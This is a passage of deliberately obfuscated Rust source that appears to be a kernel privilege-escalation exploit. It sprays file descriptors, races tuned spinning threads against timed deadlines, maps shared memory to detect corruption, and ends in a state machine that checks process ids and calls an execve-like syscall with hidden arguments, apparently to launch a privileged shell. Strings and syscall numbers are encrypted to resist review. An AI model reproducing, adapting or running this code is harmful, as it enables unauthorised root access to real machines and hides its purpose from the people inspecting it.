        let mut v = 0u32;
        for ylt0mr in 1..=5 {
            if i0q1nu.dso5v3[ylt0mr].load(Ordering::Acquire) == dffbtu {
                v |= 1u32 << ylt0mr;
            }
        }
        v
    }

    fn oafh3x(i0q1nu: &QTQCG, dffbtu: u64, o928h1: i64) -> bool {
        let mut v = 0u32;
        loop {
            for ylt0mr in 1..=5 {
                let qyrisi = 1u32 << ylt0mr;
                if v & qyrisi == 0
                    && i0q1nu.dso5v3[ylt0mr].load(Ordering::Acquire) == dffbtu
                {
                    v |= qyrisi;
                }
            }
            if v & 0x3e == 0x3e {
                return true;
            }
            if (s83ruy() as i64) > o928h1 {
                return false;
            }
            core::hint::spin_loop();
        }
    }

    fn znvlgx(i0q1nu: &QTQCG, dfr87n: u64, o928h1: i64) -> bool {
        loop {
            if i0q1nu.spo67j.load(Ordering::Acquire) == dfr87n {
                return true;
            }
            if (s83ruy() as i64) > o928h1 {
                return false;
            }
            core::hint::spin_loop();
        }
    }

    fn cddhtv(j9xgs7: u32) -> (i32, R8I2U) {
        let mut yf0n94 = R8I2U::default();
        let h3bs6n = unsafe { x2y7s8(gtoy32(29) as i64, j9xgs7 as i64, &mut yf0n94 as *mut R8I2U) };
        (h3bs6n as i32, yf0n94)
    }

    fn ow9su1(w3mv0z: i32, f39y2c: i64, eaybmj: usize) -> *mut u8 {
        let q4n1sw = unsafe {
            x3m9p0(std::ptr::null_mut(), eaybmj, C2T7J5 | C3T7J6, C5M8B1 | C5M8B2, w3mv0z, f39y2c)
        };
        if q4n1sw == (-1isize) as *mut c_void {
            return std::ptr::null_mut();
        }
        q4n1sw as *mut u8
    }

    fn tmzzkq() -> String {
        match std::fs::read_to_string(crate::q7k::f8(crate::s!(KMYC2FLY))) {
            Ok(fxjda3) => fxjda3.trim().to_string(),
            Err(uo92ta) => crate::q7k::f12(
                crate::s!(KCRSPQAB),
                &[&uo92ta.raw_os_error().unwrap_or(0)],
            ),
        }
    }

    fn i1zgn2() -> String {
        std::fs::read_to_string(crate::q7k::f8(crate::s!(KVKSUBHC)))
            .map(|fxjda3| fxjda3.trim().to_string())
            .unwrap_or_default()
    }

    fn sebtb1(ulcnx5: u64) -> u64 {
        vjvwpk(s83ruy().saturating_sub(ulcnx5)) / 1_000_000
    }

    fn b40k2e() -> u64 {
        vjvwpk(s83ruy())
    }

    fn l492og(v: i64, oiyyvf: i64) -> i64 {
        if v == 0 {
            return -999999;
        }
        let fs2gkr = v - oiyyvf;
        if fs2gkr >= 0 {
            vjvwpk(fs2gkr as u64) as i64
        } else {
            -(vjvwpk((-fs2gkr) as u64) as i64)
        }
    }

    fn pd3bp3(v: &[i64]) -> i64 {
        let mut fxjda3 = v.to_vec();
        fxjda3.sort_unstable();
        fxjda3[fxjda3.len() / 2]
    }

    fn ntrjw1() -> Result<String, i32> {
        let pr9kzt = std::process::Command::new(crate::q7k::f8(crate::s!(KCGWT5SA)))
            .args([
                crate::q7k::f8(crate::s!(KZK6ZRAB)),
                crate::q7k::f8(crate::s!(KL8LB333)),
                crate::q7k::f8(crate::s!(KTD66986)),
            ])
            .output()
            .map_err(|e| e.raw_os_error().unwrap_or(-1))?;
        if !pr9kzt.status.success() {
            return Err(pr9kzt.status.code().unwrap_or(-2));
        }
        Ok(String::from_utf8_lossy(&pr9kzt.stdout).into_owned())
    }

    fn yuq45y() -> Result<Option<u64>, i32> {
        let oiyyvf = ntrjw1()?;
        Ok(i36ddk(&oiyyvf))
    }

    fn waki94(d7jzx7: u32) -> Result<Option<(u64, u64, u64)>, i32> {
        let oiyyvf = ntrjw1()?;
        Ok(urbm2b(&oiyyvf, d7jzx7))
    }

    #[derive(Default)]
    struct QVFUD {
        sfdisb: i64,
        lw50fm: i64,
    }

    type QKVTQ = fn(&QTQCG, &mut QVFUD) -> u64;

    #[inline(always)]
    fn fdtx5v(qoe4lu: u64) -> u64 {
        qoe4lu ^ (gtoy32(20) & 0xffff_ffff)
    }

    fn d19v8c(i0q1nu: &QTQCG, _tmk1j2: &mut QVFUD) -> u64 {
        if !i0q1nu.mhex8a.load(Ordering::Acquire) || i0q1nu.nlf4ih.load(Ordering::Acquire) {
            fdtx5v(9)
        } else {
            fdtx5v(1)
        }
    }

    fn blb2ya(_b8jsoe: &QTQCG, v5u75k: &mut QVFUD) -> u64 {
        v5u75k.sfdisb = unsafe { x2y7s8(gtoy32(23) as i64) };
        v5u75k.lw50fm = unsafe { x2y7s8(gtoy32(24) as i64) };
        fdtx5v(2)
    }

    fn nkh2kv(_b8jsoe: &QTQCG, v5u75k: &mut QVFUD) -> u64 {
        if v5u75k.sfdisb != 0 && v5u75k.lw50fm != 0 {
            fdtx5v(9)
        } else {
            fdtx5v(3)
        }
    }

    fn v86uj1(i0q1nu: &QTQCG, _tmk1j2: &mut QVFUD) -> u64 {
        if i0q1nu.cftn6b.swap(true, Ordering::AcqRel) {
            fdtx5v(9)
        } else {
            fdtx5v(4)
        }
    }

    fn wis7ib(i0q1nu: &QTQCG, v5u75k: &mut QVFUD) -> u64 {
        let apeqyw = unsafe { x2y7s8(gtoy32(27) as i64) } as i32;
        let o7hd5e = unsafe { x2y7s8(gtoy32(25) as i64) } as i32;
        let xnh4iw = unsafe { x2y7s8(gtoy32(26) as i64) } as i32;
        i0q1nu.ahtad3.store(apeqyw as u32, Ordering::Relaxed);
        i0q1nu.cmzlme.store(v5u75k.sfdisb, Ordering::Relaxed);
        i0q1nu.fe7joq.store(v5u75k.lw50fm, Ordering::Relaxed);
        i0q1nu.w54dtv.store(o7hd5e as i64, Ordering::Relaxed);
        i0q1nu.h324bk.store(xnh4iw as i64, Ordering::Relaxed);
        fdtx5v(5)
    }

    fn xsffcg(i0q1nu: &QTQCG, _tmk1j2: &mut QVFUD) -> u64 {
        let oe31q7 = unsafe { x2y7s8(gtoy32(22) as i64, 0i64, 0i64, 0i64) } as i32;
        let fpqinl = if oe31q7 < 0 { fsos1s() } else { 0 };
        i0q1nu.ffxufx.store(oe31q7, Ordering::Relaxed);
        i0q1nu.igm12t.store(fpqinl, Ordering::Relaxed);
        fdtx5v(6)
    }

    fn i2ycnw(i0q1nu: &QTQCG, _tmk1j2: &mut QVFUD) -> u64 {
        let sfcqke = unsafe { x2y7s8(gtoy32(21) as i64, 0i64, 0i64, 0i64) } as i32;
        let kjx959 = if sfcqke < 0 { fsos1s() } else { 0 };
        i0q1nu.jae6s6.store(sfcqke, Ordering::Relaxed);
        i0q1nu.wdovtn.store(kjx959, Ordering::Relaxed);
        fdtx5v(7)
    }

    fn pfzml0(i0q1nu: &QTQCG, _tmk1j2: &mut QVFUD) -> u64 {
        let sv6f1b = unsafe { x2y7s8(gtoy32(23) as i64) } as i32;
        let up8sj8 = unsafe { x2y7s8(gtoy32(24) as i64) } as i32;
        let pw3191 = unsafe { x2y7s8(gtoy32(25) as i64) } as i32;
        let r3mzqb = unsafe { x2y7s8(gtoy32(26) as i64) } as i32;
        i0q1nu.zw3rad.store(sv6f1b as i64, Ordering::Relaxed);
        i0q1nu.ef25hq.store(up8sj8 as i64, Ordering::Relaxed);
        i0q1nu.v9jams.store(pw3191 as i64, Ordering::Relaxed);
        i0q1nu.i6k8qm.store(r3mzqb as i64, Ordering::Relaxed);
        fdtx5v(8)
    }

    fn ehf0qy(i0q1nu: &QTQCG, _tmk1j2: &mut QVFUD) -> u64 {
        let cy58e7 = crate::q7k::f9(crate::s!(KWUBTWBZ));
        let kuatqd = crate::q7k::f9(crate::s!(KWUBTWBZ));
        let vc45wu = crate::q7k::f9(crate::s!(KGD97GKW));
        let q6bkvb = crate::q7k::f9(crate::s!(K5B59C59));
        let up8sj8 = crate::q7k::f9(crate::s!(KPZLUSRH));
        let guagfb = crate::q7k::f9(crate::s!(K4542T7L));
        let v4a8wi = crate::q7k::f9(crate::s!(K34S4XM8));
        let yez520 = crate::q7k::f9(crate::s!(K4VAJSVP));
        let p99mtu: [*const u8; 3] = [kuatqd.as_ptr(), vc45wu.as_ptr(), std::ptr::null()];
        let k5bsip: [*const u8; 6] = [
            q6bkvb.as_ptr(), up8sj8.as_ptr(), guagfb.as_ptr(), v4a8wi.as_ptr(), yez520.as_ptr(), std::ptr::null(),
        ];
        let y7uwqk = unsafe {
            x2y7s8(
                gtoy32(28) as i64,
                cy58e7.as_ptr() as *const c_void,
                p99mtu.as_ptr(),
                k5bsip.as_ptr(),
            ) as i32
        };
        let xpwryy = if y7uwqk < 0 { fsos1s() } else { 0 };
        i0q1nu.sbn30j.store(y7uwqk, Ordering::Relaxed);
        i0q1nu.vx9qcw.store(xpwryy, Ordering::Relaxed);
        i0q1nu.nlf4ih.store(true, Ordering::Release);
        fdtx5v(9)
    }

    static QSITZ: [QKVTQ; 9] = [d19v8c, blb2ya, nkh2kv, v86uj1, wis7ib, xsffcg, i2ycnw, pfzml0, ehf0qy];
    static QGPZH: AtomicU64 = AtomicU64::new(0);

    fn o3o7k1(i0q1nu: &QTQCG) {
        let mut s89p6d = QVFUD::default();
        let mut kjjyrt = fdtx5v(0);
        let mut cjjm1s = 0u32;
        while cjjm1s < 32 {
            cjjm1s += 1;
            let nqgj7g = s83ruy();
            if !ffbtqc(nqgj7g) {
                QGPZH.store(cosg49(nqgj7g), Ordering::Relaxed);
            }
            let d8lcz3 = ((kjjyrt ^ (gtoy32(20) & 0xffff_ffff)) & 0xff) as usize;
            if d8lcz3 >= QSITZ.len() {
                break;
            }
            kjjyrt = QSITZ[d8lcz3](i0q1nu, &mut s89p6d);
        }
    }

    pub fn mpfr2e() {
        let ulcnx5 = s83ruy();
        let j6ixq6: Vec<String> = std::env::args().collect();
        let wgm44m: usize = j6ixq6.get(1).and_then(|s| s.parse().ok()).unwrap_or(20);
        let fs2gkr: i64 = j6ixq6.get(2).and_then(|s| s.parse().ok()).unwrap_or(400);
        let qbx4i4: i64 = j6ixq6.get(3).and_then(|s| s.parse().ok()).unwrap_or(100);
        let zhflj7: i64 = j6ixq6.get(4).and_then(|s| s.parse().ok()).unwrap_or(30000);
        let vjkz2r: usize = j6ixq6.get(5).and_then(|s| s.parse().ok()).unwrap_or(100);
        let dpuuvp: i64 = j6ixq6.get(6).and_then(|s| s.parse().ok()).unwrap_or(20000);
        let x85ab6: i64 = j6ixq6.get(7).and_then(|s| s.parse().ok()).unwrap_or(5000);
        let luhbrl: i64 = j6ixq6.get(8).and_then(|s| s.parse().ok()).unwrap_or(50000);
        let k91lzr: usize = j6ixq6.get(9).and_then(|s| s.parse().ok()).unwrap_or(128);
        let gn40qo: usize = j6ixq6.get(10).and_then(|s| s.parse().ok()).unwrap_or(1);
        let oqy8py = qfihnq(j6ixq6.get(11));
        let kee39z = qfihnq(j6ixq6.get(12));
        let pet341: u64 = j6ixq6.get(13).and_then(|s| s.parse().ok()).unwrap_or(1);
        let qojhb6: u64 = j6ixq6.get(14).and_then(|s| s.parse().ok()).unwrap_or(0);
        let tkvvbz: usize = j6ixq6.get(15).and_then(|s| s.parse().ok()).unwrap_or(8);
        let ohgvy4: u64 = j6ixq6.get(16).and_then(|s| s.parse().ok()).unwrap_or(1);
        let zt3l1l: usize = j6ixq6.get(17).and_then(|s| s.parse().ok()).unwrap_or(5);
        let hzve2y = j6ixq6.get(18).and_then(|s| wquqbm(s)).filter(|v| *v != 0);

        let h8f1jr = i1zgn2();
        crate::q7k::f13(
            crate::s!(KXHJJ66S),
            &[&h8f1jr, &u7crii(&h8f1jr), &sebtb1(ulcnx5)],
        );
        if !u7crii(&h8f1jr) {
            crate::q7k::f13(crate::s!(KYNTPNR4), &[]);
            return;
        }

        let jmi3th: Option<u64>;
        let mut fhgujf: Option<[u64; 10]> = None;
        match yuq45y() {
            Ok(Some(lse3i9)) => {
                let h3bs6n = tn2iad(crate::q7v::V2, lse3i9);
                let dqavps = h3bs6n[0] != 0;
                let fxjda3 = h3bs6n[1];
                let waw44r = h3bs6n[2].wrapping_sub(fxjda3);
                crate::q7k::f13(
                    crate::s!(K5Z8T792),
                    &[&X9(lse3i9), &X9(waw44r), &X9(fxjda3), &dqavps],
                );
                if dqavps {
                    let mut lnhysg = [0u64; 10];
                    lnhysg.copy_from_slice(&h3bs6n[2..12]);
                    fhgujf = Some(lnhysg);
                    jmi3th = Some(fxjda3);
                } else {
                    jmi3th = None;
                }
            }
            Ok(None) => {
                crate::q7k::f13(crate::s!(KCF8C2WT), &[]);
                jmi3th = None;
            }
            Err(uo92ta) => {
                crate::q7k::f13(crate::s!(K499ESAX), &[&uo92ta]);
                jmi3th = None;
            }
        }

        let (nmbyt1, w2zl2o, o1ibei): (u64, [u64; 10], &str) = match (hzve2y, jmi3th) {
            (Some(fxjda3), Some(hxrgso)) => {
                let h3bs6n = tn2iad(crate::q7v::V3, fxjda3);
                if h3bs6n[0] == 0 || h3bs6n[1] != hxrgso {
                    crate::q7k::f13(crate::s!(KT9DNU2L), &[&X9(fxjda3), &X9(hxrgso)]);
                    return;
                }
                let mut lnhysg = [0u64; 10];
                lnhysg.copy_from_slice(&h3bs6n[2..12]);
                (h3bs6n[1], lnhysg, crate::q7k::f8(crate::s!(K9HBGRS2)))
            }
            (Some(fxjda3), None) => {
                let h3bs6n = tn2iad(crate::q7v::V3, fxjda3);
                if h3bs6n[0] == 0 {
                    crate::q7k::f13(crate::s!(KK35RZMX), &[&X9(fxjda3)]);
                    return;
                }
                let mut lnhysg = [0u64; 10];
                lnhysg.copy_from_slice(&h3bs6n[2..12]);
                (h3bs6n[1], lnhysg, crate::q7k::f8(crate::s!(KQ7LYPHU)))
            }
            (None, Some(hxrgso)) => {
                let lnhysg = fhgujf.unwrap_or([0u64; 10]);
                (hxrgso, lnhysg, crate::q7k::f8(crate::s!(K3UT883U)))
            }
            (None, None) => {
                crate::q7k::f13(crate::s!(KWVHWZGE), &[]);
                return;
            }
        };

        let iefxkm = oqy8py.unwrap_or(w2zl2o[1]);
        let ggkp4v = kee39z.unwrap_or(w2zl2o[2]);
        let i4v1hg = w2zl2o[3];
        let uwfd82 = w2zl2o[4];
        let ycew92 = w2zl2o[5];
        let d9zw62 = w2zl2o[6];
        let sfcqke = w2zl2o[7];
        let zen48t = w2zl2o[8];
        let btzapv = w2zl2o[9];
        let koj1i9 = gtoy32(19);
        if d9zw62 < koj1i9 || sfcqke < koj1i9 || zen48t < koj1i9 || btzapv < koj1i9 || ycew92 < koj1i9 || i4v1hg < koj1i9 {
            crate::q7k::f13(crate::s!(KD6GJCD2), &[&X9(nmbyt1)]);
            return;
        }
        crate::q7k::f13(
            crate::s!(KJ3BDJJL),
            &[
                &X9(nmbyt1), &o1ibei, &X9(iefxkm), &X9(ggkp4v), &X9(i4v1hg), &X9(uwfd82),
                &X9(ycew92), &X9(d9zw62), &X9(sfcqke), &X9(zen48t), &X9(btzapv), &sebtb1(ulcnx5),
            ],
        );
        crate::q7k::f13(
            crate::s!(K3GK85Y5),
            &[
                &wgm44m, &fs2gkr, &qbx4i4, &zhflj7, &vjkz2r, &dpuuvp, &x85ab6, &luhbrl,
                &k91lzr, &gn40qo, &X9(iefxkm), &X9(ggkp4v), &pet341, &qojhb6, &tkvvbz,
                &ohgvy4, &zt3l1l, &zda7y8(), &tmzzkq(), &h8f1jr, &sebtb1(ulcnx5),
            ],
        );
        if k91lzr < 16 {
            crate::q7k::f13(crate::s!(KM6FST3Z), &[]);
            return;
        }

        u6zdaf(0);
        let fhwjhq = ulfk7p();
        if fhwjhq >= 0 {
            let sbpmxd = pn24qi(0);
            let _ = unsafe { x1b3n4(fhwjhq, &sbpmxd, mem::size_of::<R8P2M>() as u32) };
            let mut uiwq89 = R8T4S { e1p2t1: 0, e1p2t2: 0 };
            let _ = unsafe { x1i9t0(fhwjhq, C9H4N2, &mut uiwq89) };
        }
        let nx9no1 = ulfk7p();
        if nx9no1 < 0 {
            crate::q7k::f13(crate::s!(K25B2DSN), &[&fsos1s()]);
            return;
        }

        let i0q1nu = Arc::new(QTQCG {
            c6aha8: AtomicU64::new(0),
            b401f5: AtomicU64::new(0),
            x7ud3u: AtomicI32::new(-1),
            sbvzjq: [const { AtomicI64::new(0) }; 6],
            x6jjtb: [const { AtomicI64::new(0) }; 6],
            wvsjs4: [const { AtomicI64::new(0) }; 6],
            ad7liy: [const { AtomicI32::new(-999) }; 6],
            ftgp3j: [const { AtomicI32::new(0) }; 6],
            dso5v3: [const { AtomicU64::new(0) }; 6],
            ir3cir: AtomicI32::new(nx9no1),
            ylgfr6: AtomicI64::new(0),
            og66al: AtomicU16::new(gtoy32(0) as u16),
            e43fkr: AtomicU64::new(0),
            vhrrgd: AtomicI64::new(0),
            hrxs8e: AtomicI64::new(0),
            ops2it: AtomicI32::new(-999),
            spo67j: AtomicU64::new(0),
            o8jra2: AtomicBool::new(false),
            ag4azq: [const { AtomicU32::new(0) }; 6],
            vvidvd: AtomicU32::new(0),
            mhex8a: AtomicBool::new(false),
            cftn6b: AtomicBool::new(false),
            nlf4ih: AtomicBool::new(false),
            ffxufx: AtomicI32::new(-999),
            igm12t: AtomicI32::new(0),
            jae6s6: AtomicI32::new(-999),
            wdovtn: AtomicI32::new(0),
            zw3rad: AtomicI64::new(-1),
            ef25hq: AtomicI64::new(-1),
            cmzlme: AtomicI64::new(-1),
            fe7joq: AtomicI64::new(-1),
            w54dtv: AtomicI64::new(-1),
            h324bk: AtomicI64::new(-1),
            v9jams: AtomicI64::new(-1),
            i6k8qm: AtomicI64::new(-1),
            ahtad3: AtomicU32::new(0),
            sbn30j: AtomicI32::new(-999),
            vx9qcw: AtomicI32::new(0),
        });

        let qoe4lu = k91lzr * a1l6j8();
        let mut bs39rg: Vec<thread::JoinHandle<()>> = Vec::new();
        let mut bhuble: Vec<(i32, *mut u8, *mut u8)> = Vec::new();
        let mut gmbenq = 0usize;
        let mut atevkw = 0usize;
        let mut hiasu2 = 0usize;
        let mut tzcow8 = 0usize;
        let mut n8rn6t = 0usize;
        let mut usm5cl = 1u32;
        let mut l7kc2p = 0u64;
        let mut ieaeo1 = 0usize;
        let mut erspe7: Vec<i64> = Vec::new();
        let mut bfyn2i = true;
        let mut l1p92e = 0usize;
        let mut vv5yiv: *mut u8 = std::ptr::null_mut();
        let mut rhv8y2 = 0u64;
        let mut bgwr2v = [0u8; QWRVN];
        let mut n40m0k = [0u8; QWRVN];
        let mut usg2nt = 0u8;

        'rounds: for wzg5qg in 0..tkvvbz.max(1) {
            if ieaeo1 >= wgm44m {
                break;
            }
            l1p92e = wzg5qg + 1;
            let f6cjhd = s83ruy();
            let mut rjzf6y: Vec<i32> = Vec::with_capacity(qoe4lu);
            let mut h2vqzi = 0usize;
            for _ in 0..qoe4lu {
                let w3mv0z = ulfk7p();
                if w3mv0z < 0 {
                    h2vqzi += 1;
                }
                rjzf6y.push(w3mv0z);
            }
            let bz5j4y = s83ruy();
            for wzdxus in 0..qoe4lu {
                if wzdxus % a1l6j8() != 0 && rjzf6y[wzdxus] >= 0 {
                    unsafe { x1c5s6(rjzf6y[wzdxus]); }
                }
            }
            let pw3191 = s83ruy();
            crate::q7k::f13(
                crate::s!(K69CC8NB),
                &[
                    &wzg5qg, &k91lzr, &qoe4lu, &h2vqzi, &(vjvwpk(bz5j4y - f6cjhd) / 1000),
                    &(vjvwpk(pw3191 - bz5j4y) / 1000), &k91lzr, &X4(&erspe7), &sebtb1(ulcnx5),
                ],
            );
            if bfyn2i {
                for ylt0mr in 1..=4 {
                    let fxjda3 = i0q1nu.clone();
                    bs39rg.push(thread::spawn(move || o9y8ql(fxjda3, ylt0mr)));
                }
                {
                    let fxjda3 = i0q1nu.clone();
                    bs39rg.push(thread::spawn(move || heu0sx(fxjda3)));
                }
                thread::sleep(std::time::Duration::from_millis(5));
                crate::q7k::f13(crate::s!(KESJST2S), &[&sebtb1(ulcnx5)]);
                bfyn2i = false;
            }

            let mut oiyyvf = gn40qo;
            let zgy4xg = k91lzr.saturating_sub(3);
            let mut d88t5a = 0usize;
            while ieaeo1 < wgm44m && oiyyvf <= zgy4xg {
                let qyrisi = ieaeo1;
                ieaeo1 += 1;
                d88t5a += 1;
                let edypvl = a1l6j8();
                let q4gxja = if usm5cl == 1 {
                    mwvm4c(iefxkm, ggkp4v, pet341, uwfd82)
                } else if usg2nt == 0 {
                    bgwr2v
                } else {
                    n40m0k
                };
                let d8lcz3 = oiyyvf * edypvl;
                let w3mv0z = rjzf6y[d8lcz3];
                rjzf6y[d8lcz3] = -1;
                if w3mv0z < 0 {
                    oiyyvf += 1;
                    continue;
                }
                gmbenq += 1;
                let vx9qkz = if ohgvy4 != 0 {
                    if erspe7.is_empty() { fs2gkr } else { pd3bp3(&erspe7) }
                } else {
                    fs2gkr
                };
                if qojhb6 & 1 != 0 {
                    let n45h1g: u32 = 1;
                    let envhj8 = unsafe {
                        x2s1o2(w3mv0z, C1W5P3, 9, &n45h1g as *const u32 as *const c_void, 4)
                    };
                    if gmbenq <= 2 {
                        crate::q7k::f13(
                            crate::s!(KE43U2MU),
                            &[&qyrisi, &w3mv0z, &envhj8, &(if envhj8 < 0 { fsos1s() } else { 0 })],
                        );
                    }
                }
                let o0799m = s83ruy() as i64;
                let q471q3 = o0799m + yux7ti(dpuuvp);
                i0q1nu.x7ud3u.store(w3mv0z, Ordering::Relaxed);
                i0q1nu.sbvzjq[1].store(q471q3, Ordering::Relaxed);
                for zbbfef in 0..4usize {
                    i0q1nu.sbvzjq[2 + zbbfef].store(
                        q471q3 + yux7ti(vx9qkz + (zbbfef as i64) * qbx4i4),
                        Ordering::Relaxed,
                    );
                }
                let o7gen4 = i0q1nu.c6aha8.fetch_add(1, Ordering::AcqRel) + 1;
                if qojhb6 & 2 != 0 {
                    let n45h1g: u32 = 1;
                    let envhj8 = unsafe {
                        x2s1o2(w3mv0z, C1W5P3, 9, &n45h1g as *const u32 as *const c_void, 4)
                    };
                    if gmbenq <= 2 {
                        crate::q7k::f13(
                            crate::s!(K9MJH2VT),
                            &[&qyrisi, &w3mv0z, &envhj8, &(if envhj8 < 0 { fsos1s() } else { 0 })],
                        );
                    }
                }
                if !oafh3x(&i0q1nu, o7gen4, q471q3 + yux7ti(1_000_000)) {
                    let v9i5f5 = iq2v8r(&i0q1nu, o7gen4);
                    crate::q7k::f13(
                        crate::s!(K35V2DW9),
                        &[&qyrisi, &oiyyvf, &X9(v9i5f5 as u64), &vjvwpk((s83ruy() as i64 - q471q3).unsigned_abs())],
                    );
                    for ylt0mr in 1..=5 {
                        if v9i5f5 & (1u32 << ylt0mr) == 0 {
                            let itepo0 = i0q1nu.x6jjtb[ylt0mr].load(Ordering::Relaxed);
                            let whvea6 = i0q1nu.wvsjs4[ylt0mr].load(Ordering::Relaxed);
                            let vg893v = if itepo0 != 0 {
                                vjvwpk((itepo0 - i0q1nu.sbvzjq[ylt0mr].load(Ordering::Relaxed)).unsigned_abs()) as i64
                            } else {
                                -1
                            };
                            let vvn5pe = if whvea6 != 0 {
                                vjvwpk((whvea6 - i0q1nu.sbvzjq[ylt0mr].load(Ordering::Relaxed)).unsigned_abs()) as i64
                            } else {
                                -1
                            };
                            crate::q7k::f13(
                                crate::s!(KHVDD78L),
                                &[
                                    &ylt0mr, &i0q1nu.ag4azq[ylt0mr].load(Ordering::Relaxed), &vg893v, &vvn5pe,
                                    &i0q1nu.ad7liy[ylt0mr].load(Ordering::Relaxed), &i0q1nu.ftgp3j[ylt0mr].load(Ordering::Relaxed),
                                ],
                            );
                        }
                    }
                    unsafe { x1c5s6(w3mv0z); }
                    oiyyvf += 1;
                    continue;
                }
                if ohgvy4 != 0 {
                    let lnu1d0 = l492og(i0q1nu.x6jjtb[1].load(Ordering::Relaxed), i0q1nu.sbvzjq[1].load(Ordering::Relaxed));
                    let w6bmyv = vjvwpk(
                        i0q1nu.wvsjs4[1].load(Ordering::Relaxed).saturating_sub(i0q1nu.x6jjtb[1].load(Ordering::Relaxed)) as u64,
                    ) as i64;
                    if lnu1d0 >= 0 && lnu1d0 <= 2000 && w6bmyv > 100 && w6bmyv <= 60000 {
                        let mut wdx4e7: Vec<i64> = Vec::new();
                        for zbbfef in 0..4usize {
                            let ylt0mr = 2 + zbbfef;
                            let sir5wh = l492og(
                                i0q1nu.x6jjtb[ylt0mr].load(Ordering::Relaxed),
                                i0q1nu.sbvzjq[ylt0mr].load(Ordering::Relaxed),
                            );
                            if sir5wh < 0 || sir5wh > 2000 {
                                continue;
                            }
                            let qo86yc = vjvwpk(
                                i0q1nu.wvsjs4[ylt0mr].load(Ordering::Relaxed).saturating_sub(i0q1nu.x6jjtb[ylt0mr].load(Ordering::Relaxed)) as u64,
                            ) as i64;
                            if qo86yc <= 100 || qo86yc > 60000 {
                                continue;
                            }
                            wdx4e7.push(w6bmyv - qo86yc + lnu1d0 - sir5wh - (zbbfef as i64) * qbx4i4);
                        }
                        if !wdx4e7.is_empty() {
                            wdx4e7.sort_unstable();
                            let qn2nbm = wdx4e7[wdx4e7.len() / 2];
                            erspe7.push(qn2nbm);
                            if erspe7.len() > zt3l1l.max(1) {
                                erspe7.remove(0);
                            }
                        }
                    }
                }
                let n7p28n = i0q1nu.ad7liy[1].load(Ordering::Relaxed);
                let vnztd7 = i0q1nu.ftgp3j[1].load(Ordering::Relaxed);
                if n7p28n != 0 {
                    atevkw += 1;
                    if atevkw <= 5 {
                        crate::q7k::f13(crate::s!(KUVZA999), &[&qyrisi, &oiyyvf, &vnztd7, &n7p28n]);
                    }
                    unsafe { x1c5s6(w3mv0z); }
                    oiyyvf += 1;
                    continue;
                }
                let y8i1w2 = s83ruy();
                if let Err(uo92ta) = rmhwt7(w3mv0z, vjkz2r) {
                    hiasu2 += 1;
                    crate::q7k::f13(
                        crate::s!(KLS8U7W7),
                        &[&qyrisi, &oiyyvf, &vjkz2r, &uo92ta.raw_os_error().unwrap_or(0), &X4(&uo92ta)],
                    );
                    unsafe { x1c5s6(w3mv0z); }
                    break 'rounds;
                }
                let mpy7zh = s83ruy();
                let t8t3m3 = vjvwpk(mpy7zh - y8i1w2);
                let abjt9v = ppki3e(qyrisi as u64);
                i0q1nu.e43fkr.store(abjt9v, Ordering::Relaxed);
                let rrgujh = s83ruy() as i64;
                let h0ikda = rrgujh + yux7ti(x85ab6);
                let fppq26 = h0ikda + yux7ti(zhflj7);
                i0q1nu.og66al.store(gtoy32(0) as u16, Ordering::Relaxed);
                i0q1nu.ylgfr6.store(h0ikda, Ordering::Relaxed);
                if usm5cl == 2 && usg2nt == 1 {
                    rrev9y(vv5yiv, d9zw62, rhv8y2 + gtoy32(10));
                }
                let b4gen2 = i0q1nu.b401f5.fetch_add(1, Ordering::AcqRel) + 1;
                k9g78k(fppq26);
                let b5va06 = s83ruy();
                unsafe { x1c5s6(w3mv0z); }
                let glw6y7 = s83ruy();
                let ze0bz2 = s83ruy();
                let (c49f33, _v_params) = cddhtv(512);
                if c49f33 >= 0 {
                    unsafe { x1f7t8(c49f33, 2, 0); }
                }
                let twsgr9 = s83ruy();
                let mut ok1loz: *mut u8 = std::ptr::null_mut();
                let mut oqevhw: *mut u8 = std::ptr::null_mut();
                let mut yz8ih5 = twsgr9;
                let vw59bp = gtoy32(4) as usize;
                if c49f33 >= 0 {
                    ok1loz = ow9su1(c49f33, C4O9U1, vw59bp);
                    if !ok1loz.is_null() {
                        h3ar5s(ok1loz, vw59bp, &q4gxja);
                    }
                    oqevhw = ow9su1(c49f33, C4O9U2, vw59bp);
                    if !oqevhw.is_null() {
                        h3ar5s(oqevhw, vw59bp, &q4gxja);
                    }
                    yz8ih5 = s83ruy();
                }
                let c4xcad = s83ruy();
                let rog8ls = znvlgx(&i0q1nu, b4gen2, s83ruy() as i64 + yux7ti(10_000_000));
                if rog8ls {
                    k9g78k((s83ruy() as i64) + yux7ti(luhbrl));
                }
                let sndku2 = {
                    let dfr87n = i0q1nu.hrxs8e.load(Ordering::Relaxed);
                    let guz1ko = i0q1nu.vhrrgd.load(Ordering::Relaxed);
                    if dfr87n > guz1ko { vjvwpk((dfr87n - guz1ko) as u64) } else { 0 }
                };
                let g7d9fq = i0q1nu.ops2it.load(Ordering::Relaxed);
                let mut w05cxv: Vec<QOAQE> = Vec::new();
                if c49f33 >= 0 && !ok1loz.is_null() && !oqevhw.is_null() {
                    std::sync::atomic::fence(Ordering::SeqCst);
                    old29h(ok1loz, &q4gxja, 0, &mut w05cxv);
                    old29h(oqevhw, &q4gxja, 1, &mut w05cxv);
                    if w05cxv.is_empty() {
                        unsafe {
                            x3u1p2(ok1loz as *mut c_void, vw59bp);
                            x3u1p2(oqevhw as *mut c_void, vw59bp);
                            x1c5s6(c49f33);
                        }
                    } else {
                        bhuble.push((c49f33, ok1loz, oqevhw));
                    }
                } else {
                    tzcow8 += 1;
                }
                let k9qx5o = vjvwpk(c4xcad - b5va06);
                let nurgo1 = vjvwpk(glw6y7 - b5va06);
                let qbtb4z = if c49f33 >= 0 { vjvwpk(twsgr9 - ze0bz2) } else { 0 };
                let c0dd1c = if c49f33 >= 0 { vjvwpk(yz8ih5 - twsgr9) } else { 0 };
                let zr0y84 = if c49f33 >= 0 && !ok1loz.is_null() && !oqevhw.is_null() {
                    vjvwpk(c4xcad - yz8ih5)
                } else {
                    0
                };
                let pbmppq = tmzzkq();
                let of2jl6 = l492og(i0q1nu.x6jjtb[1].load(Ordering::Relaxed), i0q1nu.sbvzjq[1].load(Ordering::Relaxed));
                let z032c6 = l492og(i0q1nu.x6jjtb[2].load(Ordering::Relaxed), i0q1nu.sbvzjq[2].load(Ordering::Relaxed));
                let nal3ai = l492og(i0q1nu.x6jjtb[3].load(Ordering::Relaxed), i0q1nu.sbvzjq[3].load(Ordering::Relaxed));
                let bcg9pk = l492og(i0q1nu.x6jjtb[4].load(Ordering::Relaxed), i0q1nu.sbvzjq[4].load(Ordering::Relaxed));
